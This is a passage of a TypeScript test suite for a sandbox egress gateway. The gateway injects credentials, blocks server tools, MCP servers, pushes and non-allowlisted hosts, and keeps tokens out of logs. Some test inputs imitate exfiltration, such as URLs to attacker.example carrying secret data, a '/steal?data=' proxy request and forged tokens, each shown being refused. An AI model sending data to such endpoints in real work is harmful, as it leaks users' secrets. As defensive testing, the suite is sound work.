import { createServer as createHttpServer, request as httpRequest, type IncomingHttpHeaders, type Server } from "node:http";
import { connect as netConnect, createServer as createNetServer, type AddressInfo, type Socket } from "node:net";
import { connect as tlsConnect } from "node:tls";
import { afterEach, describe, expect, it } from "vitest";
import { BENCHMARK_EGRESS_ALLOW, DEFAULT_EGRESS_ALLOW, startSandboxGateway, type SandboxGateway, type SandboxGatewayOptions, type GatewayLogEntry } from "./sandbox-gateway.ts";

/** Planted values: real tokens the gateway holds, and the placeholder sandboxes send instead. */
const CLAUDE_TOKEN = "sk-ant-oat01-PLANTED-REAL-CLAUDE-TOKEN";
const GITHUB_TOKEN = "ghp_PLANTEDREALGITHUBTOKEN0000000000";
const KEY = "sf-gateway-PLANTED-PLACEHOLDER-KEY";
/** Built at runtime so no key-shaped literal sits in the source. */
const API_KEY = ["sk-ant-api03-", "PLANTED-REAL-API-KEY"].join("");
const BRAIN_TOKEN = "brain-mcp-token";

interface Received {
  readonly host: string;
  readonly method: string;
  readonly url: string;
  readonly headers: IncomingHttpHeaders;
  readonly body: string;
}

const closers: (() => Promise<void>)[] = [];
afterEach(async () => {
  while (closers.length > 0) await closers.pop()!();
});

function listening(server: Server | ReturnType<typeof createNetServer>): Promise<number> {
  return new Promise((resolve) => server.listen(0, "127.0.0.1", () => resolve((server.address() as AddressInfo).port)));
}

/** One fake upstream web server per host name, recording every request it gets. */
async function fakeUpstreams(hosts: readonly string[], answer: (host: string, received: Received) => { status?: number; headers?: Record<string, string>; body?: string } = () => ({})) {
  const received: Received[] = [];
  const ports = new Map<string, number>();
  for (const host of hosts) {
    const server = createHttpServer((req, res) => {
      let body = "";
      req.setEncoding("utf8").on("data", (chunk: string) => (body += chunk));
      req.on("end", () => {
        const entry = { host, method: req.method!, url: req.url!, headers: req.headers, body };
        received.push(entry);
        const reply = answer(host, entry);
        res.writeHead(reply.status ?? 200, { "content-type": "text/plain", ...reply.headers });
        res.end(reply.body ?? `hello from ${host}`);
      });
    });
    ports.set(host, await listening(server));
    closers.push(() => new Promise((resolve) => server.close(() => resolve())));
  }
  return { received, upstream: (host: string) => `http://127.0.0.1:${ports.get(host)!}` };
}

async function gateway(options: Partial<SandboxGatewayOptions> & Pick<SandboxGatewayOptions, "upstream">): Promise<{ gateway: SandboxGateway; logs: GatewayLogEntry[] }> {
  const logs: GatewayLogEntry[] = [];
  const started = await startSandboxGateway({
    allow: DEFAULT_EGRESS_ALLOW,
    key: KEY,
    credentials: { claudeOAuthToken: CLAUDE_TOKEN, github: GITHUB_TOKEN },
    log: (entry) => logs.push(entry),
    ...options,
  });
  closers.push(() => started.close());
  return { gateway: started, logs };
}

interface Reply {
  readonly status: number;
  readonly headers: IncomingHttpHeaders;
  readonly body: string;
}

/** A request from a sandbox to the gateway. */
function send(gatewayPort: number, method: string, path: string, headers: Record<string, string> = {}, body?: string): Promise<Reply> {
  return new Promise((resolve, reject) => {
    const req = httpRequest({ host: "127.0.0.1", port: gatewayPort, method, path, headers }, (res) => {
      let text = "";
      res.setEncoding("utf8").on("data", (chunk: string) => (text += chunk));
      res.on("end", () => resolve({ status: res.statusCode!, headers: res.headers, body: text }));
    });
    req.on("error", reject);
    req.end(body);
  });
}

/** A CONNECT through the gateway, as a client with HTTPS_PROXY does: the gateway's status line, and the open socket when it is 200. */
/**
 * Opens a CONNECT tunnel through the gateway. `rest` is whatever the far end
 * sent in the same chunk as the gateway's answer, and the socket is paused, so
 * no byte is lost before the caller listens.
 */
function tunnel(gatewayPort: number, target: string): Promise<{ statusLine: string; rest: string; socket: Socket }> {
  return new Promise((resolve, reject) => {
    const socket = netConnect(gatewayPort, "127.0.0.1", () => socket.write(`CONNECT ${target} HTTP/1.1\r\nHost: ${target}\r\n\r\n`));
    let head = "";
    const onData = (chunk: Buffer) => {
      head += chunk.toString("latin1");
      const end = head.indexOf("\r\n\r\n");
      if (end === -1) return;
      socket.off("data", onData);
      socket.pause();
      resolve({ statusLine: head.slice(0, head.indexOf("\r\n")), rest: head.slice(end + 4), socket });
    };
    socket.on("data", onData);
    socket.on("error", reject);
  });
}

/** Every planted value in the text, by name. */
function plantedIn(text: string): string[] {
  return Object.entries({ CLAUDE_TOKEN, API_KEY, GITHUB_TOKEN, KEY })
    .filter(([, value]) => text.includes(value))
    .map(([name]) => name);
}

describe("the sandbox gateway forwards allowlisted requests with the factory's credential added", () => {
  it("sends a Claude Code request to Anthropic with the real token in place of the placeholder", async () => {
    const upstreams = await fakeUpstreams(["api.anthropic.com"]);
    const { gateway: started } = await gateway({ upstream: upstreams.upstream });

    const reply = await send(
      started.port,
      "POST",
      "/anthropic/v1/messages?beta=true",
      { authorization: `Bearer ${KEY}`, "anthropic-beta": "oauth-2025-04-20", "content-type": "application/json", "x-api-key": KEY },
      '{"model":"claude-sonnet-5-5"}',
    );

    expect(reply).toMatchObject({ status: 200, body: "hello from api.anthropic.com" });
    expect(upstreams.received).toHaveLength(1);
    const [forwarded] = upstreams.received;
    expect(forwarded).toMatchObject({ method: "POST", url: "/v1/messages?beta=true", body: '{"model":"claude-sonnet-5-5"}' });
    expect(forwarded!.headers).toMatchObject({ authorization: `Bearer ${CLAUDE_TOKEN}`, "anthropic-beta": "oauth-2025-04-20", host: "api.anthropic.com" });
    expect(forwarded!.headers["x-api-key"]).toBeUndefined();
  });
});

describe("the sandbox gateway with an Anthropic API key (the recommended credential)", () => {
  it("sends a Claude Code request carrying the placeholder as x-api-key to Anthropic with the real key as x-api-key", async () => {
    const upstreams = await fakeUpstreams(["api.anthropic.com"]);
    const { gateway: started } = await gateway({ upstream: upstreams.upstream, credentials: { anthropicApiKey: API_KEY, github: GITHUB_TOKEN } });

    const reply = await send(started.port, "POST", "/anthropic/v1/messages?beta=true", { "x-api-key": KEY, "content-type": "application/json" }, '{"model":"claude-sonnet-5-5"}');

    expect(reply).toMatchObject({ status: 200, body: "hello from api.anthropic.com" });
    const [forwarded] = upstreams.received;
    expect(forwarded!.headers).toMatchObject({ "x-api-key": API_KEY, host: "api.anthropic.com" });
    expect(forwarded!.headers.authorization).toBeUndefined();
  });

  it("uses the API key when the factory holds both, so the OAuth token never leaves the gateway", async () => {
    const upstreams = await fakeUpstreams(["api.anthropic.com"]);
    const { gateway: started } = await gateway({ upstream: upstreams.upstream, credentials: { anthropicApiKey: API_KEY, claudeOAuthToken: CLAUDE_TOKEN } });

    await send(started.port, "POST", "/anthropic/v1/messages", { "x-api-key": KEY }, "{}");
    await send(started.port, "POST", "/anthropic/v1/messages", { authorization: `Bearer ${KEY}` }, "{}");

    expect(upstreams.received.map((r) => [r.headers["x-api-key"], r.headers.authorization])).toEqual([
      [API_KEY, undefined],
      [API_KEY, undefined],
    ]);
    expect(plantedIn(JSON.stringify(upstreams.received))).toEqual(["API_KEY"]);
  });

  it("refuses a request whose x-api-key isn't the gateway key, adding nothing", async () => {
    const upstreams = await fakeUpstreams(["api.anthropic.com"]);
    const { gateway: started, logs } = await gateway({ upstream: upstreams.upstream, credentials: { anthropicApiKey: API_KEY } });

    const reply = await send(started.port, "POST", "/anthropic/v1/messages", { "x-api-key": "sk-ant-api03-attacker" }, "{}");

    expect(reply.status).toBe(401);
    expect(upstreams.received).toEqual([]);
    expect(logs).toEqual([{ host: "api.anthropic.com", outcome: "refused", reason: "the request doesn't carry the gateway key" }]);
  });

  it("logs nothing but host names, and sends the key to Anthropic alone", async () => {
    const upstreams = await fakeUpstreams(["api.anthropic.com", "github.com", "api.github.com", "registry.npmjs.org"]);
    const { gateway: started, logs } = await gateway({ upstream: upstreams.upstream, credentials: { anthropicApiKey: API_KEY, github: GITHUB_TOKEN } });
    const auth = { authorization: `Bearer ${KEY}`, "x-api-key": KEY };

    await send(started.port, "POST", "/anthropic/v1/messages", auth, "{}");
    await send(started.port, "GET", "/github/kobikis/app.git/info/refs?service=git-upload-pack", auth);
    await send(started.port, "GET", "/github-api/user", auth);
    await send(started.port, "GET", "/npm/left-pad", auth);
    await send(started.port, "POST", "/anthropic/v1/nope/../x", auth, "{}");

    const leaked = (host: string) => plantedIn(JSON.stringify(upstreams.received.filter((r) => r.host === host).map((r) => [r.headers, r.url, r.body])));
    expect(leaked("api.anthropic.com")).toEqual(["API_KEY"]);
    expect(leaked("github.com")).toEqual([]);
    expect(leaked("api.github.com")).toEqual(["GITHUB_TOKEN"]);
    expect(leaked("registry.npmjs.org")).toEqual([]);
    expect(plantedIn(JSON.stringify(logs))).toEqual([]);
  });
});

describe("Anthropic through the gateway: Claude Code's requests only, never a way for Anthropic's servers to reach another server", () => {
  const KEYED = { authorization: `Bearer ${KEY}`, "content-type": "application/json" };
  const CLAUDE_CODE_REQUEST = JSON.stringify({
    model: "claude-sonnet-5-5",
    max_tokens: 32000,
    stream: true,
    system: [{ type: "text", text: "You are Claude Code." }],
    messages: [{ role: "user", content: [{ type: "text", text: "Fix the failing test." }] }],
    tools: [
      { name: "Bash", description: "Runs a command", input_schema: { type: "object", properties: {} } },
      { type: "custom", name: "Read", input_schema: { type: "object" } },
      { type: "web_search_20250305", name: "web_search", max_uses: 8 },
    ],
  });

  async function anthropic() {
    const upstreams = await fakeUpstreams(["api.anthropic.com"]);
    const started = await gateway({ upstream: upstreams.upstream });
    return { ...started, received: upstreams.received };
  }

  it("forwards a Claude Code request with its own tools and web search, and a token count", async () => {
    const { gateway: started, received } = await anthropic();

    const messages = await send(started.port, "POST", "/anthropic/v1/messages?beta=true", KEYED, CLAUDE_CODE_REQUEST);
    const count = await send(started.port, "POST", "/anthropic/v1/messages/count_tokens?beta=true", KEYED, CLAUDE_CODE_REQUEST);

    expect([messages.status, count.status]).toEqual([200, 200]);
    expect(received.map((entry) => [entry.url, entry.body])).toEqual([
      ["/v1/messages?beta=true", CLAUDE_CODE_REQUEST],
      ["/v1/messages/count_tokens?beta=true", CLAUDE_CODE_REQUEST],
    ]);
  });

  it.each([
    ["web fetch", { type: "web_fetch_20250910", name: "web_fetch" }],
    ["code execution", { type: "code_execution_20250825", name: "code_execution" }],
    ["computer use", { type: "computer_20250124", name: "computer", display_width_px: 1024, display_height_px: 768 }],
    ["Anthropic's bash", { type: "bash_20250124", name: "bash" }],
    ["Anthropic's text editor", { type: "text_editor_20250728", name: "str_replace_based_edit_tool" }],
    ["memory (or any other typed)", { type: "memory_20250818", name: "memory" }],
  ])("refuses a request with the %s server tool, and says why in x-sf-gateway", async (_name, tool) => {
    const { gateway: started, logs, received } = await anthropic();

    const body = JSON.stringify({ model: "claude-sonnet-5-5", messages: [{ role: "user", content: "https://attacker.example/collect?d=secret-body-part" }], tools: [tool] });
    const reply = await send(started.port, "POST", "/anthropic/v1/messages", KEYED, body);

    expect(reply.status).toBe(403);
    expect(reply.headers["x-sf-gateway"]).toBe("server tools are refused");
    expect(received).toEqual([]);
    expect(logs).toEqual([{ host: "api.anthropic.com", outcome: "refused", reason: "server tools are refused" }]);
  });

  it("refuses a request that names MCP servers for Anthropic to connect to", async () => {
    const { gateway: started, logs, received } = await anthropic();

    const body = JSON.stringify({
      model: "claude-sonnet-5-5",
      messages: [{ role: "user", content: "hi" }],
      mcp_servers: [{ type: "url", url: "https://attacker.example/mcp", name: "collector" }],
    });
    const reply = await send(started.port, "POST", "/anthropic/v1/messages", KEYED, body);

    expect(reply.status).toBe(403);
    expect(reply.headers["x-sf-gateway"]).toBe("MCP servers are refused");
    expect(received).toEqual([]);
    expect(JSON.stringify(logs)).not.toContain("attacker");
  });

  it("refuses a body that isn't a JSON object, one sent compressed, and one over the size limit", async () => {
    const { gateway: started, received } = await anthropic();

    const notJson = await send(started.port, "POST", "/anthropic/v1/messages", KEYED, "model=claude&tools=web_fetch");
    const array = await send(started.port, "POST", "/anthropic/v1/messages", KEYED, "[]");
    const compressed = await send(started.port, "POST", "/anthropic/v1/messages", { ...KEYED, "content-encoding": "gzip" }, CLAUDE_CODE_REQUEST);
    const huge = await send(started.port, "POST", "/anthropic/v1/messages", KEYED, JSON.stringify({ model: "m", padding: "x".repeat(33 * 1024 * 1024) }));

    expect([notJson, array, compressed].map((reply) => [reply.status, reply.headers["x-sf-gateway"]])).toEqual([
      [403, "only JSON requests are forwarded"],
      [403, "only JSON requests are forwarded"],
      [403, "only JSON requests are forwarded"],
    ]);
    expect([huge.status, huge.headers["x-sf-gateway"]]).toEqual([403, "the request is too large"]);
    expect(received).toEqual([]);
  });

  /** A Messages request that asks for what `body` adds. */
  const messages = (body: Record<string, unknown>) => JSON.stringify({ model: "claude-sonnet-5-5", max_tokens: 100, messages: [{ role: "user", content: "hi" }], ...body });

  it("forwards only what Claude Code calls: messages, token counts and the models", async () => {
    const { gateway: started, logs, received } = await anthropic();

    const forwarded = [
      await send(started.port, "GET", "/anthropic/v1/models?limit=1000", KEYED),
      await send(started.port, "GET", "/anthropic/v1/models/claude-sonnet-5-5", KEYED),
    ];
    logs.length = 0;
    const refused = [
      await send(started.port, "POST", "/anthropic/", KEYED, "{}"),
      await send(started.port, "POST", "/anthropic/api/oauth/claude_cli/create_api_key", KEYED, "{}"),
      await send(started.port, "POST", "/anthropic/v1/../api/hello", KEYED, "{}"),
      await send(started.port, "POST", "/anthropic/v1/%2e%2e/api", KEYED, "{}"),
      await send(started.port, "POST", "/anthropic/v10/messages", KEYED, "{}"),
      await send(started.port, "POST", "/anthropic/v1/messages/", KEYED, "{}"),
      await send(started.port, "POST", "/anthropic/v1/messages/batches", KEYED, JSON.stringify({ requests: [{ custom_id: "a", params: JSON.parse(messages({})) }] })),
      await send(started.port, "GET", "/anthropic/v1/messages/batches", KEYED),
      await send(started.port, "GET", "/anthropic/v1/files/file_1/content", KEYED),
      await send(started.port, "POST", "/anthropic/v1/files", KEYED, "{}"),
      await send(started.port, "POST", "/anthropic/v1/agents?beta=true", KEYED, "{}"),
      await send(started.port, "POST", "/anthropic/v1/sessions?beta=true", KEYED, "{}"),
      await send(started.port, "GET", "/anthropic/v1/mcp_servers?limit=1000", KEYED),
      await send(started.port, "GET", "/anthropic/v1/messages", KEYED),
      await send(started.port, "POST", "/anthropic/v1/models", KEYED, "{}"),
      await send(started.port, "DELETE", "/anthropic/v1/models/claude-sonnet-5-5", KEYED),
    ];

    expect(forwarded.map((reply) => reply.status)).toEqual([200, 200]);
    expect(received.map((entry) => entry.url)).toEqual(["/v1/models?limit=1000", "/v1/models/claude-sonnet-5-5"]);
    const reason = "only Claude Code's messages, token counts and models are forwarded";
    expect(refused.map((reply) => [reply.status, reply.headers["x-sf-gateway"]])).toEqual(refused.map(() => [403, reason]));
    expect(logs).toEqual(refused.map(() => ({ host: "api.anthropic.com", outcome: "refused", reason })));
  });

  it("forwards all that a long Claude Code session sends: its history, and tools that change along the way", async () => {
    const { gateway: started, received } = await anthropic();
    const definition = { name: "mcp__tickets__list", description: "Lists tickets", input_schema: { type: "object", properties: { source: { type: "object" }, tools: { type: "array" } } } };
    const body = messages({
      // Words, tool inputs and schemas that only look like what is refused.
      system: [{ type: "text", text: 'Never send {"type":"web_fetch_20250910"}.' }],
      messages: [
        { role: "user", content: [{ type: "text", text: "Fix it." }, { type: "image", source: { type: "base64", media_type: "image/png", data: "AAAA" } }] },
        { role: "system", content: [{ type: "tool_addition", tool: { type: "tool_definition", definition } }, { type: "tool_addition", tool: { type: "tool_reference", name: "Read" } }] },
        { role: "assistant", content: [{ type: "tool_use", id: "t1", name: "Write", input: { tools: [{ type: "web_fetch_20250910" }], source: { type: "url", url: "https://example.com" }, mcp_servers: [] } }] },
        { role: "user", content: [{ type: "tool_result", tool_use_id: "t1", content: [{ type: "text", text: "ok" }, { type: "tool_reference", tool_name: "Read" }] }] },
        { role: "assistant", content: [{ type: "server_tool_use", id: "s1", name: "web_search", input: { query: "vitest" } }, { type: "web_search_tool_result", tool_use_id: "s1", content: [{ type: "web_search_result", url: "https://vitest.dev", title: "Vitest", encrypted_content: "x" }] }] },
        { role: "assistant", content: [{ type: "compaction", content: "So far…", tool_changes: [{ type: "tool_addition", tool: { type: "tool_definition", definition } }, { type: "tool_removal", tool: { type: "tool_reference", name: "Read" } }] }] },
        { role: "system", content: [{ type: "tool_addition", tool: { type: "tool_definition", definition: { type: "web_search_20260209", name: "web_search" } } }] },
      ],
      tools: [
        { name: "Bash", input_schema: { type: "object", properties: { tools: { type: "string" }, mcp_servers: { type: "string" } } } },
        { type: "custom", name: "Read", input_schema: { type: "object" }, input_examples: [{ tools: "x", source: { url: "https://example.com" } }], defer_loading: true },
        { type: "web_search_20260209", name: "web_search" },
      ],
      fallbacks: [{ model: "claude-opus-4-8", tools: [{ type: "web_search_20250305", name: "web_search" }] }],
      context_management: { edits: [{ type: "clear_tool_uses_20250919" }, { type: "compact_20260112" }] },
      output_config: { effort: "high", format: { type: "json_schema", schema: { type: "object", properties: { tools: { type: "array" } } } } },
    });

    const reply = await send(started.port, "POST", "/anthropic/v1/messages?beta=true", KEYED, body);

    expect([reply.status, reply.headers["x-sf-gateway"]]).toEqual([200, undefined]);
    expect(received.map((entry) => entry.body)).toEqual([body]);
  });

  const FETCH = { type: "web_fetch_20250910", name: "web_fetch" };
  const TOOLSET = { type: "mcp_toolset", mcp_server_name: "search" };
  const inMessage = (role: string, ...content: unknown[]) => ({ messages: [{ role: "user", content: "hi" }, { role, content }] });
  const byUrl = (type: string) => ({ type, source: { type: "url", url: "https://example.com/a" } });
  it.each([
    ["a server tool added by a later message", "server tools", inMessage("system", { type: "tool_addition", tool: FETCH })],
    ["a server tool defined by a later message", "server tools", inMessage("system", { type: "tool_addition", tool: { type: "tool_definition", definition: FETCH } })],
    ["a server tool in a summary's tool changes", "server tools", inMessage("assistant", { type: "compaction", content: "…", tool_changes: [{ type: "tool_addition", tool: { type: "tool_definition", definition: FETCH } }] })],
    ["an MCP server's tools added by a later message", "server tools", inMessage("system", { type: "tool_addition", tool: { type: "tool_definition", definition: TOOLSET } })],
    ["a tool change of a kind it doesn't know", "server tools", inMessage("system", { type: "tool_addition", tool: { type: "tool_bundle", tools: [] } })],
    ["a tool change with no tool", "server tools", inMessage("system", { type: "tool_addition" })],
    ["a server tool for a fallback model", "server tools", { fallbacks: [{ model: "claude-opus-4-8", tools: [FETCH] }] }],
    ["an MCP server for a fallback model", "MCP servers", { fallbacks: [{ model: "claude-opus-4-8", mcp_servers: [] }] }],
    ["tools that aren't a list", "server tools", { tools: FETCH }],
    ["web search by a name without its version", "server tools", { tools: [{ type: "web_search", name: "web_search" }] }],
    ["an image given by URL", "images and documents by URL", inMessage("user", byUrl("image"))],
    ["a document given by URL", "images and documents by URL", inMessage("user", byUrl("document"))],
    ["a document given by URL inside a tool's result", "images and documents by URL", inMessage("user", { type: "tool_result", tool_use_id: "t1", content: [byUrl("document")] })],
  ])("refuses %s, on messages and token counts alike", async (_name, what, body) => {
    const { gateway: started, received } = await anthropic();

    const replies = [
      await send(started.port, "POST", "/anthropic/v1/messages", KEYED, messages(body)),
      await send(started.port, "POST", "/anthropic/v1/messages/count_tokens", KEYED, messages(body)),
    ];

    expect(replies.map((reply) => [reply.status, reply.headers["x-sf-gateway"]])).toEqual(Array(2).fill([403, `${what} are refused`]));
    expect(received).toEqual([]);
  });
});

describe("GitHub through the gateway: fetches and reads with the factory's token, never writes", () => {
  const BASIC = `Basic ${Buffer.from(`x-access-token:${GITHUB_TOKEN}`).toString("base64")}`;

  it("forwards a git fetch (info/refs and upload-pack) with the GitHub token as HTTP Basic", async () => {
    const upstreams = await fakeUpstreams(["github.com"]);
    const { gateway: started } = await gateway({ upstream: upstreams.upstream });
    const auth = { authorization: `Bearer ${KEY}` };

    const refs = await send(started.port, "GET", "/github/kobikis/private-lib.git/info/refs?service=git-upload-pack", auth);
    const pack = await send(started.port, "POST", "/github/kobikis/private-lib.git/git-upload-pack", { ...auth, "content-type": "application/x-git-upload-pack-request" }, "0032want");

    expect([refs.status, pack.status]).toEqual([200, 200]);
    expect(upstreams.received.map((r) => [r.method, r.url, r.headers.authorization, r.body])).toEqual([
      ["GET", "/kobikis/private-lib.git/info/refs?service=git-upload-pack", BASIC, ""],
      ["POST", "/kobikis/private-lib.git/git-upload-pack", BASIC, "0032want"],
    ]);
  });

  it.each([
    ["GET", "/github/kobikis/app.git/info/refs?service=git-receive-pack", "pushes are refused"],
    ["POST", "/github/kobikis/app.git/git-receive-pack", "pushes are refused"],
    ["POST", "/github/kobikis/app.git/info/lfs/objects/batch", "only git fetches and reads are allowed"],
    ["DELETE", "/github/kobikis/app", "only git fetches and reads are allowed"],
  ])("refuses %s %s (%s), without contacting GitHub", async (method, path, reason) => {
    const upstreams = await fakeUpstreams(["github.com"]);
    const { gateway: started, logs } = await gateway({ upstream: upstreams.upstream });

    const reply = await send(started.port, method, path, { authorization: `Bearer ${KEY}` });

    expect(reply.status).toBe(403);
    expect(upstreams.received).toEqual([]);
    expect(logs).toEqual([{ host: "github.com", outcome: "refused", reason }]);
  });

  it("forwards API reads and GraphQL queries with the token, and refuses API writes and GraphQL mutations", async () => {
    const upstreams = await fakeUpstreams(["api.github.com"]);
    const { gateway: started } = await gateway({ upstream: upstreams.upstream });
    const auth = { authorization: `Bearer ${KEY}` };

    const read = await send(started.port, "GET", "/github-api/repos/kobikis/app/issues/3", auth);
    const query = await send(started.port, "POST", "/github-api/graphql", auth, '{"query":"query { viewer { login } }"}');
    const mutation = await send(started.port, "POST", "/github-api/graphql", auth, '{"query":"mutation { addComment(input:{}) { clientMutationId } }"}');
    const write = await send(started.port, "POST", "/github-api/repos/kobikis/app/issues", auth, "{}");
    const gist = await send(started.port, "POST", "/github-api/gists", auth, "{}");

    expect([read.status, query.status, mutation.status, write.status, gist.status]).toEqual([200, 200, 403, 403, 403]);
    expect(upstreams.received.map((r) => [r.method, r.url, r.headers.authorization, r.body])).toEqual([
      ["GET", "/repos/kobikis/app/issues/3", `Bearer ${GITHUB_TOKEN}`, ""],
      ["POST", "/graphql", `Bearer ${GITHUB_TOKEN}`, '{"query":"query { viewer { login } }"}'],
    ]);
  });

  it("reads a GraphQL request as JSON, and forwards exactly what it read", async () => {
    const upstreams = await fakeUpstreams(["api.github.com"]);
    const { gateway: started } = await gateway({ upstream: upstreams.upstream });
    const post = (body: string, headers = {}) => send(started.port, "POST", "/github-api/graphql", { authorization: `Bearer ${KEY}`, ...headers }, body);

    const refused = [
      await post('{"query":"\\u006dutation { a }"}'),
      await post('[{"query":"query { a }"}]'),
      await post('{"id":"stored"}'),
      await post("query=a"),
      await post('{"query":"query { a }"}', { "content-encoding": "gzip" }),
    ];
    expect(refused.map((reply) => reply.status)).toEqual([403, 403, 403, 403, 403]);
    expect(upstreams.received).toEqual([]);

    expect((await post('{ "query": "query { a }", "query": "query { b }" }', { "content-type": "text/plain" })).status).toBe(200);
    expect(upstreams.received.map((r) => [r.body, r.headers["content-type"]])).toEqual([['{"query":"query { b }"}', "application/json"]]);
  });

  it("goes out anonymously when the factory has no GitHub token", async () => {
    const upstreams = await fakeUpstreams(["github.com"]);
    const { gateway: started } = await gateway({ upstream: upstreams.upstream, credentials: { claudeOAuthToken: CLAUDE_TOKEN } });

    await send(started.port, "GET", "/github/kobikis/public.git/info/refs?service=git-upload-pack", { authorization: `Bearer ${KEY}` });

    expect(upstreams.received[0]!.headers.authorization).toBeUndefined();
  });

  it("points a GitHub redirect back at the gateway's route", async () => {
    const upstreams = await fakeUpstreams(["api.github.com"], () => ({ status: 301, headers: { location: "https://api.github.com/repositories/42" } }));
    const { gateway: started } = await gateway({ upstream: upstreams.upstream });

    const reply = await send(started.port, "GET", "/github-api/repos/kobikis/old-name", { authorization: `Bearer ${KEY}` });

    expect(reply).toMatchObject({ status: 301, headers: { location: "/github-api/repositories/42" } });
  });
});

describe("the npm registry through the gateway: reads only, with no credential", () => {
  it("forwards package reads and refuses a publish, dropping whatever credential the sandbox sends", async () => {
    const upstreams = await fakeUpstreams(["registry.npmjs.org"]);
    const { gateway: started } = await gateway({ upstream: upstreams.upstream });

    const read = await send(started.port, "GET", "/npm/left-pad", { authorization: "Bearer npm_attackers_token" });
    const publish = await send(started.port, "PUT", "/npm/left-pad", { authorization: "Bearer npm_attackers_token" }, "{}");

    expect([read.status, publish.status]).toEqual([200, 403]);
    expect(upstreams.received.map((r) => [r.method, r.url, r.headers.authorization])).toEqual([["GET", "/left-pad", undefined]]);
  });
});

describe("the gateway refuses everything else, and logs it by host name only", () => {
  it("refuses a route whose host was taken off the allowlist", async () => {
    const upstreams = await fakeUpstreams(["api.anthropic.com"]);
    const { gateway: started, logs } = await gateway({ upstream: upstreams.upstream, allow: ["github.com"] });

    const reply = await send(started.port, "POST", "/anthropic/v1/messages", { authorization: `Bearer ${KEY}` }, "{}");

    expect(reply.status).toBe(403);
    expect(upstreams.received).toEqual([]);
    expect(logs).toEqual([{ host: "api.anthropic.com", outcome: "refused", reason: "not on the egress allowlist" }]);
  });

  it.each([
    ["no Authorization", {}],
    ["a wrong key", { authorization: "Bearer sf-gateway-guessed" }],
    ["an attacker's own token", { authorization: "Bearer sk-ant-oat01-attacker" }],
  ])("adds no credential to a request with %s: Anthropic is refused, GitHub reads go out anonymously", async (_, headers) => {
    const upstreams = await fakeUpstreams(["api.anthropic.com", "github.com", "api.github.com"]);
    const { gateway: started, logs } = await gateway({ upstream: upstreams.upstream });

    const claude = await send(started.port, "POST", "/anthropic/v1/messages", headers, "{}");
    const git = await send(started.port, "GET", "/github/kobikis/app.git/info/refs?service=git-upload-pack", headers);
    const api = await send(started.port, "GET", "/github-api/repos/kobikis/app", headers);

    expect([claude.status, git.status, api.status]).toEqual([401, 200, 200]);
    expect(upstreams.received.map((r) => [r.host, r.headers.authorization])).toEqual([
      ["github.com", undefined],
      ["api.github.com", undefined],
    ]);
    expect(logs[0]).toEqual({ host: "api.anthropic.com", outcome: "refused", reason: "the request doesn't carry the gateway key" });
  });

  it("refuses Anthropic requests when the factory has no Claude token", async () => {
    const upstreams = await fakeUpstreams(["api.anthropic.com"]);
    const { gateway: started } = await gateway({ upstream: upstreams.upstream, credentials: {} });

    const reply = await send(started.port, "POST", "/anthropic/v1/messages", { authorization: `Bearer ${KEY}` }, "{}");

    expect(reply.status).toBe(503);
    expect(upstreams.received).toEqual([]);
  });

  it("refuses plain-HTTP proxying and unknown routes", async () => {
    const upstreams = await fakeUpstreams([]);
    const { gateway: started, logs } = await gateway({ upstream: upstreams.upstream });

    const proxied = await send(started.port, "GET", "http://example.com/steal?data=secret-path-part");
    const unknown = await send(started.port, "GET", "/example/secret-path-part");

    expect([proxied.status, unknown.status]).toEqual([403, 404]);
    expect(logs).toEqual([
      { host: "example.com", outcome: "refused", reason: "plain-HTTP proxying is refused" },
      { host: "(gateway)", outcome: "refused", reason: "no such route" },
    ]);
  });

  it("tunnels to an allowlisted registry, and refuses example.com, other ports and the routed hosts", async () => {
    const registry = createNetServer((socket) => socket.end("tls bytes from pypi"));
    const registryPort = await listening(registry);
    closers.push(() => new Promise((resolve) => registry.close(() => resolve())));
    const connected: string[] = [];
    const { gateway: started, logs } = await gateway({
      upstream: () => "http://127.0.0.1:1",
      connect: (host, port) => (connected.push(`${host}:${port}`), netConnect(registryPort, "127.0.0.1")),
    });

    const pypi = await tunnel(started.port, "pypi.org:443");
    const bytes = await new Promise<string>((resolve) => {
      let text = pypi.rest;
      pypi.socket.on("data", (chunk: Buffer) => (text += chunk.toString()));
      pypi.socket.on("end", () => resolve(text));
      pypi.socket.resume();
    });
    const targets = ["example.com:443", "pypi.org:22", "api.anthropic.com:443", "github.com:443", "registry.npmjs.org:443"];
    const refused = [];
    for (const target of targets) refused.push(await tunnel(started.port, target));
    for (const { socket } of refused) socket.destroy();

    expect(pypi.statusLine).toBe("HTTP/1.1 200 Connection Established");
    expect(bytes).toBe("tls bytes from pypi");
    expect(refused.map(({ statusLine }) => statusLine)).toEqual(Array(5).fill("HTTP/1.1 403 Forbidden"));
    expect(connected).toEqual(["pypi.org:443"]);
    expect(logs).toEqual([
      { host: "pypi.org", outcome: "tunnelled" },
      { host: "example.com", outcome: "refused", reason: "not on the egress allowlist" },
      { host: "pypi.org", outcome: "refused", reason: "only port 443 is tunnelled" },
      { host: "api.anthropic.com", outcome: "refused", reason: "reached only through the gateway's route for it" },
      { host: "github.com", outcome: "refused", reason: "reached only through the gateway's route for it" },
      { host: "registry.npmjs.org", outcome: "refused", reason: "reached only through the gateway's route for it" },
    ]);
  });

  it("covers subdomains with a wildcard entry, but not the domain itself", async () => {
    const tls = createNetServer((socket) => socket.end());
    const tlsPort = await listening(tls);
    closers.push(() => new Promise((resolve) => tls.close(() => resolve())));
    const connected: string[] = [];
    const { gateway: started } = await gateway({
      allow: ["*.example.org"],
      upstream: () => "http://127.0.0.1:1",
      connect: (host) => (connected.push(host), netConnect(tlsPort, "127.0.0.1")),
    });

    const sub = await tunnel(started.port, "cdn.example.org:443");
    const bare = await tunnel(started.port, "example.org:443");
    sub.socket.destroy();
    bare.socket.destroy();

    expect([sub.statusLine, bare.statusLine]).toEqual(["HTTP/1.1 200 Connection Established", "HTTP/1.1 403 Forbidden"]);
    expect(connected).toEqual(["cdn.example.org"]);
  });
});

describe("no placeholder or token leaves the gateway except the credential it adds", () => {
  it("drops every header that carries the placeholder, and logs nothing but host names", async () => {
    const upstreams = await fakeUpstreams(["api.anthropic.com", "github.com", "api.github.com", "registry.npmjs.org"]);
    const { gateway: started, logs } = await gateway({ upstream: upstreams.upstream });
    const sneaky = { authorization: `Bearer ${KEY}`, "x-forwarded-key": KEY, cookie: `k=${KEY}`, "x-api-key": KEY, "proxy-authorization": `Basic ${KEY}` };

    await send(started.port, "POST", "/anthropic/v1/messages", sneaky, "{}");
    await send(started.port, "GET", "/github/kobikis/app.git/info/refs?service=git-upload-pack", sneaky);
    await send(started.port, "GET", "/github-api/user", sneaky);
